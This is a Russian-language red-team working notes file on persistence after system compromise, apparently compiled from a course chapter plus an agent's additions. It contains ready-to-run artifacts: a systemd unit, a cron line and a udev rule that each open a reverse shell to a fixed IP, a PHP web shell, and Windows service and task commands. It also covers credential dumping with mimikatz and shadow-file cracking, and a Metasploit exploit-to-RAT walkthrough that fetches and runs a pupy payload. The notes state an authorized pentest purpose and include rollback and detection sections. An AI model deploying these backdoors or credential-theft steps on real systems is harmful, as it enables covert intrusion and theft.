# 🔒 Закрепление доступа (Persistence) — рабочий конспект

> Источник: глава учебного курса «Закрепление доступа» (26.12.2026) + MITRE ATT&CK (ID сверены) +
> дополнения агента: **Windows** (в главе был только Linux) и **что реально работает в 2027**.
> Для чего: пентест заказчика, Standoff365 (Bootcamp / Cyberbattle), red team.
> ⚠️ Только в рамках разрешённого скоупа. После работы — **обязательный откат** (см. §9).
> Дата правки: 26.12.2026.

---

## 0. Что это и зачем

**Закрепление доступа (Persistence)** — набор методов, которыми атакующий сохраняет доступ к системе
после перезагрузки, смены учётных данных, действий администратора или команды реагирования.

**Зачем:** первичный доступ легко потерять. Причины потери: перебои сети, нестабильная нагрузка,
вмешательство ИБ/администратора, перезагрузка, ротация паролей. Потерять доступ критично —
повторно его можно уже не получить.

**Когда выполняется:** сразу после успешного первичного захвата (но не раньше, чем понял,
что за система и кто в ней ходит).

**В MITRE ATT&CK:**
- **TA0003 Persistence** — основная тактика (наша тема);
- **TA0004 Privilege Escalation** — часто рядом (закрепиться от админа надёжнее);
- **TA0005 Stealth** (ранее Defense Evasion) — скрытность: маскировка процесса, rootkit.

> Главный принцип: **закрепление = компромисс между скрытностью, устойчивостью и сложностью**.
> Чем «глубже» метод (ядро), тем он устойчивее и незаметнее — и тем сложнее реализовать и отладить.
> На практике почти всегда выигрывает не самый крутой метод, а тот, который **не заметят**.

---

## 1. Словарь

| Термин | Что это |
|---|---|
| **Backdoor** | скрытый способ доступа в обход штатной аутентификации |
| **RAT** (Remote Access Tool) | программа удалённого управления (pupy, Sliver, Havoc, Cobalt Strike) |
| **Rootkit** | ПО, скрывающее своё присутствие, меняя поведение ОС |
| **Bootkit** | закрепление до загрузки ОС (загрузчик, UEFI) — переживает переустановку |
| **eBPF** | технология ядра Linux: программы на C в песочнице внутри ядра (мониторинг/перехват) |
| **PAM** | Pluggable Authentication Modules — модули аутентификации Linux (свой модуль = свой пароль) |
| **Web shell** | скрипт на сервере, дающий выполнение команд через HTTP |
| **systemd / cron / udev** | менеджер служб / планировщик / правила устройств в Linux |
| **WMI, BITS, Winlogon, AppInit** | механизмы Windows, через которые можно автозапустить код |
| **Golden Ticket** | поддельный Kerberos-билет (нужен хеш krbtgt) — доступ «навсегда» в домене |

---

## 2. Карта категорий по «инвазивности»

| Категория | Что делает | Заметность | Устойчивость | ATT&CK |
|---|---|---|---|---|
| **A. Легитимный доступ** | не меняем систему: используем найденные пароли/ключи | 🟢 низкая | 🟡 до смены пароля | T1552, T1003, T1110 |
| **B. Изменение механизмов доступа** | новый юзер, ключ в `authorized_keys`, sudoers | 🔴 высокая (аудит) | 🟡 до ревизии | T1136.001, T1098.004 |
| **C. Сервисы и внешние программы** | systemd, cron, web shell, служба Windows, WMI | 🟡 средняя | 🟢 высокая | T1543, T1505.003, T1053 |
| **D. Ядро ОС и системные службы** | rootkit, eBPF, PAM-бэкдор, bootkit | 🟢 почти не видно | 🟢 переживает обновления | T1014, T1556.003, T1542.003 |

---

## 3. Категория A — легитимный доступ (систему не трогаем)

**Плюсы:** наименее заметно — в системе не появляется изменений. **Минусы:** при обнаружении
инцидента первым делом меняют пароли/ключи → доступ теряется; можно потерять и по воле админа.

**Откуда брать креды:**

- **Из файлов ОС** — энумерация: `linpeas`, `winPEAS`, поиск ключей в `~/.ssh`, конфигах, `.env`, истории.
- **Из хешей** — `john` / `hashcat`:
  ```bash
  # Linux: shadow -> john
  sudo cp /etc/shadow /tmp/shadow
  sudo unshadow /etc/passwd /tmp/shadow > /tmp/unshadowed
  john /tmp/unshadowed

  # hashcat: -m 0 = MD5, -a 0 = словарь
  hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
  ```
  Также: радужные таблицы (компромисс время/память), атака «дней рождения» (коллизии),
  онлайн-сервисы по хешам. Разница подходов — в том, где проверяется пароль (локально/удалённо)
  и до/после хеширования.
- **Перебор по сети** — `hydra`, `patator`, `nmap --script ssh-brute`:
  ```bash
  patator ssh_login host=192.168.0.1 user=admin password=FILE0 0=/path/passwords.txt -x ignore:fgrep='Permission denied'
  nmap --script ssh-brute --script-args userdb=users.txt,passdb=pass.txt <target>
  ```
  Минус: на цели нужен инструмент (или портативный бинарник) → шум, аудит, EDR.
- **Из памяти процессов** (Linux): `mimipenguin`, `truffleproc`, `3snake` (ssh/sudo/su),
  `SSHPry2.0` (терминал), `Gimmecredz`. Ручной путь: найти процесс, снять дамп, искать строки:
  ```bash
  ps -ef | grep authenticator
  ./dump-memory.sh 2027
  strings *.dump | grep -i pass
  ```
  **Windows:** `mimikatz` (LSASS), `procdump`/`comsvcs.dll MiniDump`, `secretsdump.py` (SAM/NTDS),
  дамп памяти через Task Manager → поиск строк.

**ATT&CK:** T1552 Unsecured Credentials, T1003 OS Credential Dumping, T1110 Brute Force.

---

## 4. Категория B — изменение легитимных механизмов доступа

Минимальные изменения: используем штатную аутентификацию, но добавляем в неё свои сущности.

**Плюсы:** просто, быстро продвигаешься по сети. **Минусы:** **крайне заметно** — изменения
учётных записей аудируются и в ОС, и в домене; админ может сменить пароль сам.

**Linux:** создать пользователя (`useradd`), добавить в `sudo`/`docker`, положить ключ в
`~/.ssh/authorized_keys` (**T1098.004**), сменить пароль, `sucrack` (перебор su).

**Windows:** `net user hacker P@ss /add`, `net localgroup administrators hacker /add`,
добавить SSH-ключ, включить RDP-пользователя, **Golden Ticket** (T1558.001).

**ATT&CK:** T1136.001 Create Account: Local Account, T1098.004 SSH Authorized Keys,
T1098.001 Additional Cloud Credentials, T1558.001 Golden Ticket.

---

## 5. Категория C — сервисы и внешние программы

Меняем конфиг или код того, что **постоянно работает** и доступно извне. Логируется на общем
уровне файловых изменений → заметить сложнее; на доступность не влияет смена паролей.

### 5.1 Linux

**systemd-служба** (T1543.002) — самый «чистый» способ:
```ini
# /etc/systemd/system/backdoor.service
[Unit]
Description=System Update
After=network.target

[Service]
Type=simple
ExecStart=/bin/sh -c 'sh -i >& /dev/tcp/192.168.0.177/9001 0>&1'
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
```
```bash
sudo systemctl enable --now backdoor.service
```

**cron** (T1053.003): `echo '* * * * * root sh -c "sh -i >& /dev/tcp/IP/9001 0>&1"' >> /etc/crontab`

**udev** (событие устройства): правило в `/etc/udev/rules.d/71-vbox-kernel-drivers.rules` —
выполнить скрипт при подключении USB:
```
ACTION=="add",ENV{DEVTYPE}=="usb_device",SUBSYSTEM=="usb",RUN+="/bin/sh -c 'sh -i >& /dev/tcp/192.168.0.177/9001 0>&1'"
```

**Прочее:** `~/.bashrc` (T1546.004), `~/.ssh/rc` (T1037.004), `authorized_keys` с `command=`,
веб-шелл (T1505.003) — `<?php system($_GET['c']); ?>`, `auto_prepend_file` в PHP,
модуль/`.htaccess` в Apache, перехват `LD_PRELOAD`, `libprocesshider` (спрятать процесс).

### 5.2 Windows (дополнение агента)

| Техника | Как | ATT&CK |
|---|---|---|
| **Служба** | `sc create evil binPath= "cmd /c ..." start= auto` | T1543.003 |
| **Планировщик** | `schtasks /create /tn upd /tr "powershell -c ..." /sc minute /mo 5 /ru SYSTEM` | T1053.005 |
| **Registry Run** | `HKCU\...\Run` / `HKLM\...\Run` | T1547.001 |
| **Startup folder** | `%APPDATA%\...\Startup` | T1547.001 |
| **WMI-подписка** | `__EventFilter` + `CommandLineEventConsumer` (живёт в WMI, файлов нет) | T1546.003 |
| **Winlogon helper** | `Shell` / `Userinit` в `HKLM\...\Winlogon` | T1547.004 |
| **AppInit_DLLs** | `HKLM\...\Windows\AppInit_DLLs` (нужна LoadAppInit) | T1546.010 |
| **Accessibility** | `sethc.exe` → `cmd.exe` (Shift x5 на экране входа) | T1546.008 |
| **PowerShell profile** | `$PROFILE` (T1546.013) | T1546.013 |
| **COM hijacking** | подменить CLSID в `HKCU\Software\Classes` | T1546.015 |
| **BITS** | `bitsadmin /transfer` — загрузка/запуск живёт в службе BITS | T1197 |
| **Office** | макросы, надстройки, `Startup` в Word/Excel | T1137 |
| **DLL hijack** | подмена DLL, которая ищется в приоритетном пути | T1574.001 |

> Быстрый аудит того, что уже есть: **Autoruns** (Sysinternals) — все точки автозапуска.

---

## 6. Категория D — ядро ОС и системные службы

Самые устойчивые и незаметные, но сложные в реализации и отладке; часто зависят от версии ОС.

- **Rootkit** (T1014) — скрывает присутствие. Пример: **TripleCross** — eBPF-rootkit для Linux
  (демонстрация наступательных возможностей eBPF).
- **LKM / модуль ядра** (T1547.006), **bootkit** (T1542.003) — переживает переустановку ОС.
- **PAM-бэкдор** (T1556.003) — свой модуль аутентификации: добавляет «мастер-пароль» и
  перехватывает введённые креды (пример: `pambd`).
- **Backdoor в sshd / бинарнике**, `LD_PRELOAD` в системе.
- **Windows:** драйверы, UEFI/bootkit, патч LSASS, SSP (Security Support Provider).

Плюс: почти не видно стандартными средствами (только анализ дампа памяти).
Минус: сложно, легко «уронить» систему; разница версий критична.

---

## 7. RAT и «удобный» доступ (практика из главы)

**Сценарий из главы (Linux, стенд со Struts 2):**

1. Эксплуатируем уязвимость через msf:
   ```
   msf6 > use exploit/multi/http/struts2_code_exec_showcase
   msf6 > set RHOSTS evil.corp
   msf6 > set TARGETURI /integration/saveGangster.action
   msf6 > set PAYLOAD cmd/unix/generic
   msf6 > set CMD id
   msf6 > exploit
   ```
2. Обратное соединение: слушаем `nc -lvp 9004`, отправляем
   `sh -i >& /dev/tcp/172.20.10.7/9004 0>&1`.
3. Готовим pupy: свой SSH-ключ в `authorized_keys` контейнера pupy, `ssh -i ~/.ssh/id_rsa -p 2022 pupy@127.0.0.1`.
4. Генерируем нагрузку: `>> gen -f client -O linux -A x64 connect` → бинарник в `output/`.
5. Отдаём по HTTP: `python3 -m http.server 3000`; на цели `wget http://IP:3000/pupy...` →
   `chmod +x pupy*` → `./pupy*`.
6. В консоли RAT: `info` (собрать сведения о хосте), `ps aux` — процесс **маскируется** под
   системный, это и даёт скрытность.

**Другие RAT/C2:** Sliver, Havoc, Mythic (open-source), Cobalt Strike (коммерция),
`persistence`-модуль Metasploit. Полезно: «Upgrading simple shells to fully interactive TTYs».

---

## 8. Что эффективнее в 2027 и в каких ситуациях

Ландшафт: EDR с eBPF/ETW, Sysmon, auditd, Falco/Tetragon (контейнеры), UEBA по аномалиям
учёток. Всё, что «легло на диск», палится быстрее. Тренд — **identity-based** и **memory-only**
закрепление: не файлы, а креды, токены, облачные сущности.

| Ситуация | Что брать | Почему |
|---|---|---|
| **Standoff / CTF, время ограничено** | `authorized_keys`, cron, systemd-юнит, веб-шелл | быстро, дёшево; скрытность не главное — важна устойчивость после revert |
| **Пентест заказчика, «тихо»** | категория A: креды из памяти/конфигов, SSH-ключи, токены; ничего не создавать | нет изменений в системе → нет следов для ИБ |
| **Красная команда против зрелого SOC** | memory-only (RAT без файла), облачные и SaaS-сущности | файлы ловят EDR/auditd; identity-закрепление вне периметра ОС |
| **Долгий доступ (месяцы)** | облако/IdP: сервисный аккаунт, OAuth-приложение, доп. MFA-фактор, VPN-сертификат; в почте — **правило пересылки** (T1114.003) | переживает пересоздание ВМ и смену паролей |
| **Контейнеры / K8s** | CronJob, DaemonSet, admission webhook, слой образа, service-account token | «машина» эфемерна — закрепляются в оркестраторе |
| **CI/CD** | workflow в GitHub Actions (`pull_request_target`), self-hosted runner, postinstall в npm/pip | доступ в пайплайн = доступ к секретам и прод-деплою |
| **Immutable-инфраструктура** (IaC, пересоздание) | только внешние каналы: креды, IdP, SaaS, почта | локальные методы умирают вместе с инстансом |
| **Против EDR на Windows** | WMI-подписка, COM hijacking, BITS | меньше «файловых» артефактов, живут в системе |
| **Нужна максимальная скрытность** | eBPF/rootkit, PAM-бэкдор | почти не видны, но дорого и рискованно |

**Что почти умерло:** брутфорс по сети как способ закрепления (lockout, MFA, EDR);
«новый админ» в домене (алерт в первую минуту).

**Детект, который надо учитывать (и предлагать в отчёте как фикс):**
- Linux: `auditd` на `/etc`, systemd-юниты, cron, `authorized_keys`, PAM, LKM/eBPF,
  контроль целостности (AIDE, osquery), `kernel.unprivileged_bpf_disabled=1`, SELinux/AppArmor.
- Windows: Sysmon (1/3/11/13), Event ID **4720** (новый юзер), **7045** (новая служба),
  **4698** (задача), 4688 (процесс), WMI-Activity, baseline реестра, Autoruns.

---

## 9. Гигиена: чистка после работы (обязательно!)

- **Веди журнал**: что внедрил, куда, как откатить. Без этого откат невозможен.
- **Проверь откат** до сдачи: удалил — убедись, что не осталось.
- Не оставлять «своих» пользователей, ключей, юнитов, задач, веб-шеллов.
- Согласовать с ИБ окно работ и контакт для эскалации; в отчёте — раздел «что внедрялось и как удалено».
- **Standoff:** `enableRevert` — 3 возврата в сутки, интервал 60 мин. Не ломать общий стенд.
- В отчёте формулировка не «я поставил бэкдор», а «доступ сохраняется после смены пароля
  и перезагрузки → риск: злоумышленник удерживает доступ месяцами → фикс: …».

---

## 10. Инструменты (что держать под рукой)

**Энумерация/аудит:** `linpeas`, `linux-smart-enumeration`, `winPEAS`, `pspy`, `Autoruns`, `osquery`.
**Креды:** `john`, `hashcat`, `mimikatz`, `secretsdump.py`, `mimipenguin`, `truffleproc`,
`3snake`, `SSHPry2.0`, `Gimmecredz`, `sucrack`.
**Закрепление/скрытность:** `pupy`, `Sliver`, `Havoc`, `libprocesshider`, `pambd`, `TripleCross`.
**Справка:** `hacktricks` (Privilege-Escalation, Container-breakouts), MITRE ATT&CK **TA0003**,
Metasploit `persistence` module, «Upgrading simple shells to fully interactive TTYs».

---

## 11. Журнал (что применял / что дало)

| Дата | Стенд | Метод | Сработало? | Заметка |
|---|---|---|---|---|
| | | | | |
